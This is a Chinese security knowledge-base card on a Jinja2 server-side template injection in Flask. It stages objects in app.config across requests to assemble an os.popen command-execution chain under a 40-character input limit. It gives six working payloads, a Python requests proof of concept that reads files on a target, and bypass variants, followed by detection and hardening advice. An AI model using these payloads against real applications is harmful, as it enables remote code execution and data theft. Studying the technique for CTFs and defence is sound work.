---
id: web-python-ssti-jinja2-config-update-cross-request-object-staging
title: Flask config 当跨请求对象暂存器：40 字符长度限制下分段拼出 lipsum→__globals__→os→popen 链
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-config-update-cross-request-object-staging
tags:
- ssti
- jinja2
- flask
- python
- length-limit
- waf-bypass
- cross-request
- state-persistence
- config
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1106
  verified_at: '2026-12-13T02:36:05+08:00'
  notes: 已对照原文核对（无图）：40字符限制与lipsum链一致；修正末步payload长度31->30；本机jinja2 3.1.2确认lipsum globals含os
url: /docs/web/python/ssti/web-python-ssti-jinja2-config-update-cross-request-object-staging/
draft: false
kb_aliases:
- SSTI 40 字符限制绕过
- config.update 跨请求暂存
- Flask config 存函数对象
- lipsum __globals__ 取 os
- 分段 SSTI payload
- 长度限制 SSTI 链分段
---

## 一句话结论

当 Flask 把用户输入拼进 `render_template_string` 且单次 payload 被硬性限制在 40 字符内时，可以把进程级全局的 `app.config`（dict 子类）当作跨请求"对象暂存器"：用 `config.update()` 依次把 `config.update` 自身（起短别名）、`__globals__` 字符串、`lipsum.__globals__`、`os` 模块、`os.popen` 函数存进 1 字符键，最后一条 `{{config.p("cat /f*").read()}}` 执行命令——每步 payload 都 ≤40 字符，把长度问题转成请求数问题，无需任何字符黑名单绕过。

## 原理

- **注入点与限制**：模板用 f-string 拼接用户参数后再 `render_template_string(template)` 渲染，`len(user) > 40` 直接拒绝。长度上限作用在**单次请求的输入串**上，而渲染期可达的对象与进程状态不受其约束。
- **config 是跨请求持久的进程级 dict**：Flask 的 `Config` 继承 `dict`，`app.config` 挂在应用对象上，同一进程内跨请求共享。`config.update()` 接受任意键值——不只配置项，**函数对象、模块、字典都能存**，值在后续请求中通过 `config.<key>`（Jinja 的 getattr 失败后回退 getitem）取回。
- **别名压缩**：`config.update` 有 13 个字符，每个后续请求都要调用它；先把它自己存进 1 字符键 `c`（`config.update(c=config.update)`），后续改用 `config.c(...)`（8 字符），每条请求省 5 字符，是把长链塞进 40 限度的关键。
- **字符串也是暂存对象**：`__globals__` 有 11 字符，存进键 `g` 后，后续只写 `config.g`（8 字符），省下 dunder 本体长度（顺带也规避可能存在的下划线黑名单）。
- **取 globals 的桥**：`lipsum` 是 Jinja2 默认全局（`jinja2.utils.generate_lorem_ipsum`），其 `__globals__` 就是 `jinja2.utils` 模块字典，其中 `import os`。Jinja 的 `obj[key]` 在对象不可下标时会回退 `getattr`，所以 `lipsum[config.g]` 等价于 `lipsum.__globals__`；再 `config.f.os`、`config.o.popen` 逐级取出 `os` 与 `os.popen`。
- **为什么必须分步**：完整链 `{{lipsum.__globals__.os.popen("cat /f*").read()}}` 远超 40 字符；而每个"取一个中间对象并存入 config"的表达式都很短（最长 34 字符），且**求值产生的对象本身可以放进 config 跨请求存活**，因此把单条长表达式拆成 6 条短表达式即可。
- **`set x=` 可省**：原文用 `{%set x=config.update(...)%}` 抑制输出，赛后复盘指出 `{{config.update(...)}}` 同样可行且更短（返回 None 渲染成 "None"，无副作用）。按原文源码的 40 字符限制核对，`{%set x=config.update(p=config.o.popen)%}` 实为 41 字符会超限，改用 `{{config.c(p=config.o.popen)}}`（30 字符）即可；实战建议直接用 `{{ }}` 短形式。
- **成立前提是"同一进程"**：config 暂存只在处理后续请求的同一进程内可见；单进程 dev server / 会话粘滞下稳定，多 worker 轮询时后续请求可能落到别的进程而取不到值。

## 触发条件

- Flask + Jinja2 SSTI（用户输入被拼进 `render_template_string` 或等价模板源码拼接）。
- 长度限制只作用于单次输入（如 40 字符），且没有对 `config`/`lipsum`/`update` 等做关键字拦截。
- 模板上下文暴露 `config`（Flask 默认注入），`lipsum` 未被移除（Jinja2 默认全局）。
- 多次请求由同一进程处理（单 worker、dev server 或会话粘滞），使 config 暂存的值可复用。
- 未启用 `SandboxedEnvironment` 等禁止属性/下标访问的沙箱。

## 利用步骤

1. 确认 SSTI：`{{7*7}}` 观察回显；确认长度上限（如恰 40 字符）。
2. 把 `config.update` 存为短别名：`{{config.update(c=config.update)}}`（34 字符）。
3. 把 `__globals__` 字符串存进 `g`：`{{config.update(g="__globals__")}}`（34 字符）。
4. 取出 lipsum 的模块 globals 存进 `f`：`{{config.c(f=lipsum[config.g])}}`（32 字符）。
5. 取 `os` 存进 `o`：`{{config.update(o=config.f.os)}}`（32 字符）。
6. 取 `os.popen` 存进 `p`：`{{config.c(p=config.o.popen)}}`（30 字符）。
7. 执行并回显：`{{config.p("cat /f*").read()}}`（30 字符）。
8. 若 4-6 步任一键取回为 None，检查是否被负载均衡换到其它进程（config 不含暂存键），重试或固定 worker。

## PoC

```python
import requests

url = "http://target:12133/"
steps = [
    '{{config.update(c=config.update)}}',       # 34 字符：别名 config.update -> config.c
    '{{config.update(g="__globals__")}}',       # 34 字符：字符串暂存
    '{{config.c(f=lipsum[config.g])}}',         # 32 字符：lipsum.__globals__
    '{{config.update(o=config.f.os)}}',         # 32 字符：os 模块
    '{{config.c(p=config.o.popen)}}',           # 30 字符：os.popen
    '{{config.p("cat /f*").read()}}',           # 30 字符：执行并回显
]
for s in steps:
    assert len(s) <= 40
    print(requests.get(url, params={"user": s}).text)
```

等价的单请求完整链（不受长度限制时）：`{{lipsum.__globals__.os.popen("cat /f*").read()}}`。

## 变体与关联

- **暂存点变体**：`config`（app 级、最稳）；应用自定义的模板全局（`app.jinja_env.globals` 里的函数/对象其模块作用域）；`session`（签名 Cookie，跨请求但需客户端往返）；`g` 只在单请求的应用上下文内，不适合跨请求。
- **桥接函数变体**：`lipsum` 可换 `cycler`、`joiner`、`namespace`、`url_for`、`get_flashed_messages` 等默认全局，凡其 `__globals__` 含 `os`/`subprocess` 即可；Flask 应用的 `url_for.__globals__` 里还有更完整的 flask 模块全局。
- **通用手法**：任何"单请求长度受限但进程状态持久"的 SSTI，都可先暂存高频长子串（`config.update`、`__globals__`、`__class__`、`__builtins__`）再分段组装；别名键用 1-2 字符。
- **与既有卡的区别**：Bottle 卡用 `%` 行语句写进程级 `__builtins__`；sget/sset 卡依赖应用自定义全局与 session；Range/random 卡用字符池逐字符重建标识符（应对字符黑名单）；长度分流卡用填充命中 WAF 分支。本卡是无字符黑名单、纯长度硬限制下用 Flask config 暂存**对象引用**的分段法。
- **关联**：[[web-python-ssti-jinja2-range-random-char-reconstruct-config-staging]]（config.update 暂存 + 字符池重建）、[[web-python-ssti-jinja-custom-globals-session-payload-assembly]]（分段拼装长度限制绕过）、[[web-python-ssti-bottle-percent-builtins-cross-request-staging]]（跨请求持久化载体）、[[web-python-ssti-length-gated-waf-filler-blacklist-split]]（长度限制 WAF 的另一类绕过）。
- **边界**：目标每请求重启/多 worker 无粘滞、`lipsum` 被移除、模板上下文不含 `config`、启用 `SandboxedEnvironment` 或属性白名单时失效。

## 检测与防御

- **修复**：不要把用户输入拼进模板源码；使用固定模板文件 + 转义参数。必须渲染用户模板时启用 `SandboxedEnvironment`，禁用属性/下标任意访问。
- **加固**：长度限制不能作为 SSTI 防护；需对语义（AST）做白名单校验。模板上下文中避免暴露可写全局对象（`config` 的 `update` 等），限制 `lipsum` 等默认 globals。
- **检测**：短时间同一路径收到多条 30-40 字符、分别包含 `config.update`/`config.c`/`config.g`/`lipsum[` 的请求；响应含 "None" 且模板回显 `hello {payload}`；应用 config 中出现异常短键（c/g/f/o/p）或函数/模块对象；同一会话后续请求读取前序请求写入的键这一行为模式。
